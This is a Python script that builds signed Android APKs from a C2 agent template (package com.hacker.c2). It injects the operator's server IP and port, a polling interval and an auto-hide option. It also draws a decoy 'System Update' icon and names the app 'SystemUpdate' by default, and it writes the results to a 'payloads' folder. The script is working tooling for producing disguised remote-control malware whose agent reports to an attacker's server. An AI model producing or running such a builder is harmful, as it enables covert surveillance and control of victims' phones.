#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
APK build pipeline - Android SDK tools (aapt2 -> javac -> d8 -> zipalign -> apksigner)
Zero external libraries; template agent project injected with server URL/app name/package.
"""
import os
import re
import shutil
import struct
import subprocess
import sys
import uuid
import zipfile
import zlib
from glob import glob

AGENT_TEMPLATE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "agent")
DEFAULT_SDK_CANDIDATES = [
    os.environ.get("ANDROID_HOME", ""),
    os.environ.get("ANDROID_SDK_ROOT", ""),
    r"C:\Android\Sdk",
    os.path.join(os.environ.get("LOCALAPPDATA", ""), "Android", "Sdk"),
]

PACKAGE_RE = re.compile(r"^[a-z][a-z0-9_]*(\.[a-z][a-z0-9_]*)+$")


class BuildError(Exception):
    pass


# ---------------------------------------------------------------- SDK discovery
def find_sdk():
    for c in DEFAULT_SDK_CANDIDATES:
        if c and os.path.isdir(os.path.join(c, "build-tools")):
            return c
    raise BuildError(
        "Android SDK nahi mila. ANDROID_HOME set karein ya SDK install karein.")


def find_build_tools(sdk):
    bt = os.path.join(sdk, "build-tools")
    vers = sorted(os.listdir(bt), reverse=True)
    if not vers:
        raise BuildError("build-tools empty: " + bt)
    # prefer >= 30 for d8/apksigner
    for v in vers:
        if v.split(".")[0].isdigit() and int(v.split(".")[0]) >= 30:
            return os.path.join(bt, v)
    return os.path.join(bt, vers[0])


def find_platform(sdk):
    plats = os.path.join(sdk, "platforms")
    for want in ("android-36", "android-37.0", "android-37", "android-35", "android-34"):
        p = os.path.join(plats, want, "android.jar")
        if os.path.isfile(p):
            return os.path.join(plats, want)
    raise BuildError("android.jar (platform 34-37) nahi mila")


def tool(bin_dir, name):
    path = os.path.join(bin_dir, name)
    return path


def run(cmd, progress, label):
    progress(f"> {label}")
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=600)
    except FileNotFoundError as e:
        raise BuildError(f"Tool not found: {cmd[0]}") from e
    if r.returncode != 0:
        tail = "\n".join((r.stdout or "").strip().splitlines()[-15:])
        tail += "\n" + "\n".join((r.stderr or "").strip().splitlines()[-15:])
        raise BuildError(f"{label} FAILED ({r.returncode})\n{tail}")
    out = (r.stdout or "").strip()
    if out:
        for line in out.splitlines()[-5:]:
            progress("    " + line)
    return r


# ---------------------------------------------------------------- PNG icon (pure python)
def _png_chunk(typ, data):
    c = struct.pack(">I", len(data)) + typ + data
    c += struct.pack(">I", zlib.crc32(typ + data) & 0xFFFFFFFF)
    return c


def write_icon_png(path, size=96):
    """Normal-looking 'System Update' icon: dark rounded square, green circle, white check."""
    def seg_dist(px, py, ax, ay, bx, by):
        vx, vy = bx - ax, by - ay
        wx, wy = px - ax, py - ay
        c1 = vx * wx + vy * wy
        c2 = vx * vx + vy * vy
        if c1 <= 0:
            return (wx * wx + wy * wy) ** 0.5
        if c2 <= c1:
            return ((px - bx) ** 2 + (py - by) ** 2) ** 0.5
        t = c1 / c2
        dx, dy = px - (ax + t * vx), py - (ay + t * vy)
        return (dx * dx + dy * dy) ** 0.5

    def shade(x, y):
        s = float(size)
        m = s * 0.08
        corner = s - m
        # outside the rounded corners -> transparent
        if x < m or y < m or x > corner or y > corner:
            if x < m and y < m and ((x - m) ** 2 + (y - m) ** 2) ** 0.5 > m:
                return (0, 0, 0, 0)
            if x > corner and y < m and ((x - corner) ** 2 + (y - m) ** 2) ** 0.5 > m:
                return (0, 0, 0, 0)
            if x < m and y > corner and ((x - m) ** 2 + (y - corner) ** 2) ** 0.5 > m:
                return (0, 0, 0, 0)
            if x > corner and y > corner and ((x - corner) ** 2 + (y - corner) ** 2) ** 0.5 > m:
                return (0, 0, 0, 0)
        # dark gradient background (#111827 -> #1e293b)
        grad = int(17 + 13 * (1 - y / s))
        bg = (grad, grad + 4, grad + 19)
        cx, cy = s / 2.0, s / 2.0
        dx, dy = x - cx, y - cy
        r = (dx * dx + dy * dy) ** 0.5
        cr = s * 0.34  # green circle radius
        if r <= cr:
            hw = s * 0.055  # checkmark half stroke
            d1 = seg_dist(x, y, s * 0.28, s * 0.56, s * 0.44, s * 0.70)
            d2 = seg_dist(x, y, s * 0.44, s * 0.70, s * 0.74, s * 0.36)
            if min(d1, d2) <= hw:
                return (255, 255, 255, 255)  # white check
            return (34, 197, 94, 255)  # green fill
        return (bg[0], bg[1], bg[2], 255)

    raw = bytearray()
    for y in range(size):
        raw.append(0)
        for x in range(size):
            r, g, b, a = shade(x, y)
            raw += bytes((r, g, b, a))
    ihdr = struct.pack(">IIBBBBB", size, size, 8, 6, 0, 0, 0)
    png = b"\x89PNG\r\n\x1a\n"
    png += _png_chunk(b"IHDR", ihdr)
    png += _png_chunk(b"IDAT", zlib.compress(bytes(raw), 9))
    png += _png_chunk(b"IEND", b"")
    with open(path, "wb") as f:
        f.write(png)


# ---------------------------------------------------------------- template prep
def prepare_template(work, package, app_name, server_url, poll_interval, auto_hide=False):
    src = os.path.join(work, "agent")
    shutil.copytree(AGENT_TEMPLATE, src)

    # move java files to new package path (skip when package == template default)
    old_pkg_dir = os.path.join(src, "src", "com", "hacker", "c2")
    new_pkg_dir = os.path.join(src, "src", *package.split("."))
    if os.path.normcase(os.path.abspath(old_pkg_dir)) != os.path.normcase(os.path.abspath(new_pkg_dir)):
        os.makedirs(os.path.dirname(new_pkg_dir), exist_ok=True)
        shutil.move(old_pkg_dir, new_pkg_dir)
    # remove only actually-empty leftover template dirs (no WinError 145)
    d = os.path.join(src, "src", "com", "hacker")
    while os.path.isdir(d) and not os.listdir(d):
        os.rmdir(d)
        d = os.path.dirname(d)

    # rewrite files
    for root, _dirs, files in os.walk(src):
        for fn in files:
            if fn.endswith((".java", ".xml")):
                p = os.path.join(root, fn)
                with open(p, "r", encoding="utf-8") as f:
                    txt = f.read()
                txt = txt.replace("com.hacker.c2", package)
                txt = txt.replace("<string name=\"app_name\">C2Agent</string>",
                                  f"<string name=\"app_name\">{app_name}</string>")
                txt = txt.replace("http://CHANGE_ME:5000", server_url)
                txt = txt.replace("<string name=\"c2_poll_interval\" translatable=\"false\">10</string>",
                                  f"<string name=\"c2_poll_interval\" translatable=\"false\">{poll_interval}</string>")
                txt = txt.replace("<string name=\"c2_auto_hide\" translatable=\"false\">false</string>",
                                  f"<string name=\"c2_auto_hide\" translatable=\"false\">{'true' if auto_hide else 'false'}</string>")
                with open(p, "w", encoding="utf-8") as f:
                    f.write(txt)

    # icon
    icon_dir = os.path.join(src, "res", "drawable")
    os.makedirs(icon_dir, exist_ok=True)
    write_icon_png(os.path.join(icon_dir, "ic_launcher.png"))
    return src


# ---------------------------------------------------------------- keystore
def ensure_keystore(keystore_dir, progress):
    ks = os.path.join(keystore_dir, "c2-debug.keystore")
    if os.path.isfile(ks):
        return ks
    keytool = shutil.which("keytool")
    if not keytool:
        raise BuildError("keytool (JDK) PATH mein nahi hai")
    run([keytool, "-genkeypair", "-keystore", ks, "-alias", "c2",
         "-storepass", "android", "-keypass", "android",
         "-dname", "CN=Android Debug, OU=C2, O=HackerAI, C=PK",
         "-keyalg", "RSA", "-keysize", "2048", "-validity", "10000"],
        progress, "keytool (debug keystore)")
    return ks


# ---------------------------------------------------------------- main build
def build(server_ip, port, app_name, package, poll_interval,
          work_root, payload_dir, keystore_dir, auto_hide=False, progress=print):
    if not PACKAGE_RE.match(package):
        raise BuildError("invalid package: " + package)
    if len(app_name) > 40 or any(ord(c) < 32 for c in app_name):
        raise BuildError("invalid app name")

    sdk = find_sdk()
    bt = find_build_tools(sdk)
    platform = find_platform(sdk)
    android_jar = os.path.join(platform, "android.jar")
    server_url = f"http://{server_ip}:{port}"

    progress(f"SDK: {sdk}")
    progress(f"build-tools: {os.path.basename(bt)}")
    progress(f"platform: {os.path.basename(platform)}")

    job = uuid.uuid4().hex[:10]
    work = os.path.join(work_root, job)
    os.makedirs(work, exist_ok=True)
    fail = None
    try:
        ks = ensure_keystore(keystore_dir, progress)
        src = prepare_template(work, package, app_name, server_url, poll_interval, auto_hide)

        # 1) compile resources
        run([tool(bt, "aapt2.exe"), "compile", "--dir",
             os.path.join(src, "res"), "-o", os.path.join(work, "compiled.zip")],
            progress, "aapt2 compile")
        run([tool(bt, "aapt2.exe"), "link", "-o", os.path.join(work, "base.apk"),
             "-I", android_jar,
             "--manifest", os.path.join(src, "AndroidManifest.xml"),
             "--java", os.path.join(work, "gen"),
             "--min-sdk-version", "21", "--target-sdk-version", "36",
             "--version-code", "1", "--version-name", "1.0",
             os.path.join(work, "compiled.zip")],
            progress, "aapt2 link")

        # 2) compile java -> dex
        java_files = []
        for base in (os.path.join(work, "gen"), os.path.join(src, "src")):
            for root, _dirs, files in os.walk(base):
                for fn in files:
                    if fn.endswith(".java"):
                        java_files.append(os.path.join(root, fn))
        classes_dir = os.path.join(work, "classes")
        os.makedirs(classes_dir, exist_ok=True)
        javac = shutil.which("javac")
        if not javac:
            raise BuildError("javac (JDK) PATH mein nahi hai")
        run([javac, "-source", "8", "-target", "8",
             "-classpath", android_jar, "-d", classes_dir] + java_files,
            progress, "javac")

        dex_dir = os.path.join(work, "dexout")
        os.makedirs(dex_dir, exist_ok=True)
        class_files = []
        for root, _dirs, files in os.walk(classes_dir):
            for fn in files:
                if fn.endswith(".class"):
                    class_files.append(os.path.join(root, fn))
        d8 = tool(bt, "d8.bat")
        run(["cmd", "/c", d8, "--release", "--lib", android_jar,
             "--output", dex_dir] + class_files, progress, "d8 (dex)")

        # 3) inject classes.dex
        apk_unsigned = os.path.join(work, "unsigned.apk")
        with zipfile.ZipFile(os.path.join(work, "base.apk"), "r") as zin, \
                zipfile.ZipFile(apk_unsigned, "w", zipfile.ZIP_DEFLATED) as zout:
            for item in zin.infolist():
                zout.writestr(item, zin.read(item.filename))
            zout.write(os.path.join(dex_dir, "classes.dex"), "classes.dex",
                       compress_type=zipfile.ZIP_STORED)

        # 4) zipalign
        aligned = os.path.join(work, "aligned.apk")
        run([tool(bt, "zipalign.exe"), "-f", "-p", "4", apk_unsigned, aligned],
            progress, "zipalign")

        # 5) sign
        out_name = f"{package.replace('.', '_')}_{job}.apk"
        final = os.path.join(payload_dir, out_name)
        signer = tool(bt, "apksigner.bat")
        run(["cmd", "/c", signer, "sign", "--ks", ks, "--ks-key-alias", "c2",
             "--ks-pass", "pass:android", "--key-pass", "pass:android",
             "--out", final, aligned], progress, "apksigner sign")
        run(["cmd", "/c", signer, "verify", "--print-certs", final],
            progress, "apksigner verify")
        for extra in glob(final + ".idsig"):
            try:
                os.remove(extra)
            except OSError:
                pass
        progress(f"DONE: {final}")
        return final
    except Exception as e:
        fail = e
        raise
    finally:
        if fail is None:
            shutil.rmtree(work, ignore_errors=True)
        else:
            progress(f"Build work kept for debugging: {work}")


if __name__ == "__main__":
    # CLI test mode
    base = os.path.dirname(os.path.abspath(__file__))
    out = build(server_ip=sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1",
                port=int(sys.argv[2]) if len(sys.argv) > 2 else 5000,
                app_name=sys.argv[3] if len(sys.argv) > 3 else "SystemUpdate",
                package=sys.argv[4] if len(sys.argv) > 4 else "com.test.c2",
                poll_interval=10,
                auto_hide=len(sys.argv) > 5 and sys.argv[5].lower() in ("1", "true", "yes"),
                work_root=os.path.join(base, "build_work"),
                payload_dir=os.path.join(base, "payloads"),
                keystore_dir=os.path.join(base, "keystore"))
    print("APK:", out)
